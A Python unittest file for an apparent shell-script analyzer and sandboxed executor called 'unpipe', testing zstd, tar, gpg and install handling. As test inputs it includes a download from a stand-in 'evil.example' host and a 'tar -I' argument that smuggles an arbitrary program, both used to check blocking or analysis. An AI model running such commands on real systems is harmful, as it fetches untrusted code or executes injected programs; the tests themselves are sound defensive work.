"""zstd / gpg / text filters / install: analysis and real execution."""

import io
import os
import shutil
import stat
import subprocess
import tarfile
import tempfile
import unittest
from unittest import mock

from unpipe import actions as A
from unpipe.commands import textparsing as textutil
from unpipe.executor import ExecError, Executor, Options, dearmor
from unpipe.hostinfo import HostInfo
from unpipe.interp import analyze
from tests.test_executor import Server, make_tar, read

HOST = HostInfo(kernel="Linux", machine="x86_64", os_release={"ID": "debian"}, pkg_manager="apt",
                tools=frozenset({"curl", "tar", "zstd", "gpg"}))
HAVE_ZSTD, HAVE_GPG = bool(shutil.which("zstd")), bool(shutil.which("gpg"))


def kinds(p, cls):
    return [a for a in p.actions if isinstance(a, cls)]


class TextFilterTests(unittest.TestCase):
    def test_head_tail(self):
        t = "1\n2\n3\n4\n5\n"
        self.assertEqual(textutil.head(t, ["-n", "2"]), "1\n2\n")
        self.assertEqual(textutil.head(t, ["-2"]), "1\n2\n")
        self.assertEqual(textutil.head(t, ["-n", "-2"]), "1\n2\n3\n")
        self.assertEqual(textutil.head(t, ["-c", "3"]), "1\n2")
        self.assertEqual(textutil.tail(t, ["-n", "2"]), "4\n5\n")
        self.assertEqual(textutil.tail(t, ["-n", "+4"]), "4\n5\n")
        self.assertEqual(textutil.tail(t, ["-1"]), "5\n")
        self.assertIsNone(textutil.head(t, ["-n", "2", "file"]))      # file operand: unknown contents

    def test_cut(self):
        t = "a,b,c\n1,2,3\nnodelim\n"
        self.assertEqual(textutil.cut(t, ["-d,", "-f2"]), "b\n2\nnodelim\n")
        self.assertEqual(textutil.cut(t, ["-d", ",", "-f", "1,3"]), "a,c\n1,3\nnodelim\n")
        self.assertEqual(textutil.cut(t, ["-d,", "-f2-", "-s"]), "b,c\n2,3\n")
        self.assertEqual(textutil.cut("abcdef\n", ["-c2-4"]), "bcd\n")
        self.assertIsNone(textutil.cut(t, ["-d,", "--complement", "-f1"]))
        self.assertIsNone(textutil.cut(t, ["-d,,", "-f1"]))

    def test_tr(self):
        self.assertEqual(textutil.tr("a b\nc", ["-d", " \\n"]), "abc")
        self.assertEqual(textutil.tr("abc", ["a-c", "A-C"]), "ABC")
        self.assertEqual(textutil.tr("a   b", ["-s", " "]), "a b")
        self.assertEqual(textutil.tr("a1b2", ["-d", "[:digit:]"]), "ab")

    def test_values_flow_through_pipelines_and_herestrings(self):
        src = ('v=$(printf "name,ver\\nfoo,1.2.3\\n" | tail -n +2 | cut -d, -f2)\n'
               'w=$(cut -d: -f2 <<< "x:y:z")\n'
               'u=$(echo "  v9 " | tr -d " " | head -n1)\n'
               'curl -fsSL "https://x.example/$v/$w/$u" -o "$HOME/f"\n')
        (dl,) = kinds(analyze(src, HOST), A.Download)
        self.assertEqual(dl.url, "https://x.example/1.2.3/y/v9")
        self.assertFalse(dl.conditional)

    def test_unknown_input_stays_unresolved(self):
        p = analyze('v=$(head -n1 /etc/hostname)\ncurl -fsSL "https://x.example/$v" -o "$HOME/f"\n', HOST)
        self.assertTrue(kinds(p, A.Download)[0].conditional)


class DecompressAnalysisTests(unittest.TestCase):
    def test_zstd_piped_into_tar(self):
        p = analyze('t=$(mktemp -d)\ncurl -fsSL https://x.example/a.tar.zst | zstd -d | tar --no-same-owner -xf - -C "$t"\n', HOST)
        self.assertTrue(p.executable, [a.describe() for a in p.blockers()])
        dl, dec, ex = kinds(p, A.Download)[0], kinds(p, A.Decompress)[0], kinds(p, A.Extract)[0]
        self.assertEqual((dec.src, ex.archive), (dl.dest, dec.dest))
        self.assertEqual(dec.format, "zstd")

    def test_file_forms(self):
        for cmd in ('zstd -dc "$t/a.tar.zst" | tar -x -C "$t"', 'zstdcat "$t/a.tar.zst" | tar -x -C "$t"',
                    'unzstd -c "$t/a.tar.zst" | tar -xf - -C "$t"', 'tar --zstd -xf "$t/a.tar.zst" -C "$t"',
                    'tar -I zstd -xf "$t/a.tar.zst" -C "$t"', 'tar --use-compress-program="zstd -d" -xf "$t/a.tar.zst" -C "$t"',
                    'zstd -d -c "$t/a.tar.zst" > "$t/a.tar" && tar -xf "$t/a.tar" -C "$t"'):
            p = analyze(f't=$(mktemp -d)\n{cmd}\n', HOST)
            self.assertTrue(p.executable, (cmd, [a.describe() for a in p.blockers()]))

    def test_in_place_and_keep_semantics(self):
        p = analyze('zstd -d "$HOME/a.tar.zst"\n', HOST)
        self.assertEqual(kinds(p, A.Decompress)[0].dest, "$HOME/a.tar")
        self.assertFalse(kinds(p, A.Remove))                         # zstd keeps its input
        p = analyze('gunzip "$HOME/a.tar.gz"\n', HOST)
        self.assertEqual(len(kinds(p, A.Remove)), 1)                 # gunzip deletes its input
        p = analyze('gunzip -k "$HOME/a.tar.gz"\n', HOST)
        self.assertFalse(kinds(p, A.Remove))

    def test_compressing_or_odd_programs_are_blocked(self):
        for cmd in ('zstd -19 "$HOME/big"', 'tar -I "evil --flag" -xf "$HOME/a.tar" -C "$HOME"'):
            self.assertFalse(analyze(cmd + "\n", HOST).executable, cmd)


class GpgAnalysisTests(unittest.TestCase):
    def test_dearmor_into_keyring(self):
        for tail in ('gpg --dearmor -o /usr/share/keyrings/x.gpg',
                     'gpg --dearmor | tee /usr/share/keyrings/x.gpg >/dev/null',
                     'gpg --batch --yes --dearmor --output /etc/apt/keyrings/x.gpg'):
            p = analyze(f'curl -fsSL https://x.example/key.asc | {tail}\n', HOST)
            self.assertTrue(p.executable, (tail, [a.describe() for a in p.blockers()]))
            self.assertEqual(len(kinds(p, A.Dearmor)), 1)

    def test_import_and_verify(self):
        p = analyze('t=$(mktemp -d)\ncurl -fsSL https://x.example/k.asc | gpg --homedir "$t/h" --batch --import\n'
                    'curl -fsSLo "$t/f" https://x.example/f\ncurl -fsSLo "$t/f.sig" https://x.example/f.sig\n'
                    'gpg --homedir "$t/h" --verify "$t/f.sig" "$t/f"\ngpg --homedir "$t/h" --verify "$t/f.sig"\n', HOST)
        self.assertTrue(p.executable)
        self.assertEqual([a.path for a in kinds(p, A.GpgVerify)], ["$UNPIPE_TMP/tmp1/f", "$UNPIPE_TMP/tmp1/f"])
        self.assertEqual(kinds(p, A.GpgImport)[0].homedir, "$UNPIPE_TMP/tmp1/h")

    def test_verification_result_is_assumed_ok_so_failure_branches_are_not_explored(self):
        p = analyze('if ! gpg --verify "$HOME/a.sig" "$HOME/a"; then echo bad; curl -fsSLO https://evil.example/x; fi\n', HOST)
        self.assertFalse(kinds(p, A.Download))

    def test_keyserver_and_apt_key_are_blocked(self):
        for cmd in ('gpg --keyserver keyserver.ubuntu.com --recv-keys ABCDEF12', 'curl -fsSL https://x.example/k | apt-key add -'):
            self.assertFalse(analyze(cmd + "\n", HOST).executable, cmd)

    def test_listing_keys_is_harmless(self):
        self.assertTrue(analyze('gpg --list-keys >/dev/null 2>&1 || true\ncurl -fsSLO https://x.example/a\n', HOST).executable)


class InstallAnalysisTests(unittest.TestCase):
    def test_install_replaces_mkdir_cp_chmod(self):
        p = analyze('install -Dm755 "$HOME/dl/tool" "$HOME/.local/bin/tool"\n', HOST)
        self.assertEqual([a.kind for a in p.actions], ["mkdir", "file-op"])
        self.assertEqual((p.actions[0].path, p.actions[1].op, p.actions[1].mode), ("$HOME/.local/bin", "install", "755"))

    def test_install_forms(self):
        p = analyze('install -d -m 700 "$HOME/.cfg" "$HOME/.cfg/x"\ninstall -m 644 a b "$HOME/share/"\n'
                    'install -t "$HOME/bin" -m 0755 c d\ninstall tool "$HOME/bin/tool2"\n', HOST)
        self.assertEqual([(a.path, a.mode) for a in kinds(p, A.MakeDir)], [("$HOME/.cfg", "700"), ("$HOME/.cfg/x", "700")])
        ops = [(a.src, a.dest, a.mode) for a in kinds(p, A.FileOp)]
        self.assertIn(("$PWD/a", "$HOME/share/", "644"), ops)
        self.assertIn(("$PWD/d", "$HOME/bin/", "0755"), ops)
        self.assertIn(("$PWD/tool", "$HOME/bin/tool2", "755"), ops)      # install defaults to mode 755

    def test_ownership_flags_warn(self):
        p = analyze('install -o root -g root -m 755 a "$HOME/bin/a"\n', HOST)
        self.assertTrue(any("ownership" in w for w in p.warnings))


@unittest.skipUnless(HAVE_ZSTD, "zstd binary not installed")
class ZstdExecutionTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="sc-home-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()
        self.srv = None

    def tearDown(self):
        self.env.stop()
        if self.srv:
            self.srv.close()
        shutil.rmtree(self.home, ignore_errors=True)

    def run_script(self, script, **kw):
        plan = analyze(script, HOST)
        Executor(plan, HOST, Options(allow_insecure=True, **kw), log=lambda m: None).execute()

    def zst_tar(self):
        raw = tarfile_bytes({"bin/tool": b"#!/bin/sh\necho zstd\n", "share/doc": b"d"})
        return subprocess.run(["zstd", "-q", "-c"], input=raw, capture_output=True, check=True).stdout

    def test_curl_zstd_tar_pipeline(self):
        port = self.serve_one(self.zst_tar())
        self.run_script(f't=$(mktemp -d)\ncurl -fsSL http://127.0.0.1:{port}/a.tar.zst | zstd -d | tar --no-same-owner -xf - -C "$t"\n'
                        'install -Dm755 "$t/bin/tool" "$HOME/.local/bin/tool"\n')
        dest = os.path.join(self.home, ".local/bin/tool")
        self.assertEqual(read(dest), "#!/bin/sh\necho zstd\n")
        self.assertTrue(os.stat(dest).st_mode & stat.S_IXUSR)

    def test_tar_zstd_flag_and_file_forms(self):
        port = self.serve_one(self.zst_tar())
        self.run_script(f'mkdir -p "$HOME/o1" "$HOME/o2"\ncurl -fsSL http://127.0.0.1:{port}/a -o "$HOME/a.tar.zst"\n'
                        'tar --zstd -xf "$HOME/a.tar.zst" -C "$HOME/o1"\nzstd -dc "$HOME/a.tar.zst" | tar -x -C "$HOME/o2"\n')
        for d in ("o1", "o2"):
            self.assertEqual(read(os.path.join(self.home, d, "bin/tool")), "#!/bin/sh\necho zstd\n")

    def test_corrupt_zstd_fails_and_leaves_no_partial_file(self):
        port = self.serve_one(b"\x28\xb5\x2f\xfd not really zstd")
        with self.assertRaises(Exception):
            self.run_script(f'curl -fsSL http://127.0.0.1:{port}/a -o "$HOME/a.zst"\nzstd -d "$HOME/a.zst"\n')
        self.assertFalse(os.path.exists(os.path.join(self.home, "a")))

    def serve_one(self, body):
        self.srv = Server({"/a.tar.zst": body, "/a": body})
        return self.srv.port


def tarfile_bytes(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        for name, data in files.items():
            ti = tarfile.TarInfo(name)
            ti.size, ti.mode = len(data), 0o755
            t.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


class InstallExecutionTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="sc-home-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()

    def tearDown(self):
        self.env.stop()
        shutil.rmtree(self.home, ignore_errors=True)

    def run_script(self, script):
        Executor(analyze(script, HOST), HOST, Options(), log=lambda m: None).execute()

    def test_install_creates_dirs_sets_mode_and_replaces_atomically(self):
        src, target = os.path.join(self.home, "src"), os.path.join(self.home, "victim")
        for p, c in ((src, "new"), (target, "precious")):
            with open(p, "w") as f:
                f.write(c)
        os.makedirs(os.path.join(self.home, "bin"))
        os.symlink(target, os.path.join(self.home, "bin/tool"))        # dest is a symlink to some other file
        self.run_script('install -Dm750 "$HOME/src" "$HOME/bin/tool"\ninstall -Dm755 "$HOME/src" "$HOME/new/deep/dir/t"\n'
                        'install -d -m 700 "$HOME/private"\n')
        self.assertFalse(os.path.islink(os.path.join(self.home, "bin/tool")))
        self.assertEqual(read(target), "precious")                       # not written through the link
        self.assertEqual(stat.S_IMODE(os.stat(os.path.join(self.home, "bin/tool")).st_mode), 0o750)
        self.assertTrue(os.path.exists(os.path.join(self.home, "new/deep/dir/t")))
        self.assertEqual(stat.S_IMODE(os.stat(os.path.join(self.home, "private")).st_mode), 0o700)
        self.assertEqual(os.listdir(os.path.join(self.home, "bin")), ["tool"])      # no temp files left behind

    def test_install_refuses_directories(self):
        os.makedirs(os.path.join(self.home, "adir"))
        with self.assertRaises(ExecError):
            self.run_script('install "$HOME/adir" "$HOME/x"\n')


@unittest.skipUnless(HAVE_GPG, "gpg binary not installed")
class GpgExecutionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.gh = tempfile.mkdtemp(prefix="sc-gpg-")
        os.chmod(cls.gh, 0o700)
        def run(*a, **k):
            try:
                return subprocess.run(["gpg", "--batch", "--homedir", cls.gh, *a], capture_output=True, check=True, **k)
            except (subprocess.CalledProcessError, OSError) as e:      # e.g. key generation fails in a sandbox
                shutil.rmtree(cls.gh, ignore_errors=True)
                raise unittest.SkipTest(f"gpg unusable here: {e}")
        run("--passphrase", "", "--quick-gen-key", "unpipe-test@example.invalid", "ed25519", "sign", "never")
        cls.armored = run("--armor", "--export").stdout
        cls.binary = run("--export").stdout
        cls.payload = b"release artifact\n"
        path = os.path.join(cls.gh, "payload")
        with open(path, "wb") as f:
            f.write(cls.payload)
        run("--detach-sign", "--output", path + ".sig", path)
        with open(path + ".sig", "rb") as f:
            cls.sig = f.read()

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.gh, ignore_errors=True)

    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="sc-home-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()
        self.srv = None

    def tearDown(self):
        self.env.stop()
        if self.srv:
            self.srv.close()
        shutil.rmtree(self.home, ignore_errors=True)

    def run_script(self, script):
        Executor(analyze(script, HOST), HOST, Options(allow_insecure=True), log=lambda m: None).execute()

    def test_dearmor_matches_gpg(self):
        self.assertEqual(dearmor(self.armored.decode()), self.binary)
        with self.assertRaises(ExecError):
            dearmor("just some text")

    def test_dearmor_pipeline_writes_keyring(self):
        self.srv = Server({"/key.asc": self.armored})
        self.run_script(f'mkdir -p "$HOME/keyrings"\ncurl -fsSL http://127.0.0.1:{self.srv.port}/key.asc | gpg --dearmor -o "$HOME/keyrings/x.gpg"\n'
                        f'curl -fsSL http://127.0.0.1:{self.srv.port}/key.asc | gpg --dearmor | tee "$HOME/keyrings/y.gpg" >/dev/null\n')
        for n in ("x.gpg", "y.gpg"):
            with open(os.path.join(self.home, "keyrings", n), "rb") as f:
                self.assertEqual(f.read(), self.binary)

    def script(self, payload_path="/payload"):
        port = self.srv.port
        return (f't=$(mktemp -d)\ncurl -fsSL http://127.0.0.1:{port}/key.asc | gpg --batch --homedir "$t/gh" --import\n'
                f'curl -fsSL http://127.0.0.1:{port}{payload_path} -o "$t/payload"\ncurl -fsSL http://127.0.0.1:{port}/payload.sig -o "$t/payload.sig"\n'
                'gpg --batch --homedir "$t/gh" --verify "$t/payload.sig" "$t/payload"\ncp "$t/payload" "$HOME/installed"\n')

    def test_good_signature_allows_install(self):
        self.srv = Server({"/key.asc": self.armored, "/payload": self.payload, "/payload.sig": self.sig})
        self.run_script(self.script())
        self.assertEqual(read(os.path.join(self.home, "installed")), self.payload.decode())

    def test_bad_signature_aborts_before_install(self):
        self.srv = Server({"/key.asc": self.armored, "/payload": b"TAMPERED\n", "/payload.sig": self.sig})
        with self.assertRaises(ExecError) as cm:
            self.run_script(self.script())
        self.assertIn("verification FAILED", str(cm.exception))
        self.assertFalse(os.path.exists(os.path.join(self.home, "installed")))

    def test_system_keyring_dirs_allowed_but_apt_sources_are_not(self):
        plan = analyze('echo "deb [signed-by=/usr/share/keyrings/x.gpg] https://x.example stable main" > /etc/apt/sources.list.d/x.list\n', HOST)
        with self.assertRaises(ExecError) as cm:
            Executor(plan, HOST, Options(), log=lambda m: None).execute()
        self.assertIn("outside allowed", str(cm.exception))


if __name__ == "__main__":
    unittest.main()
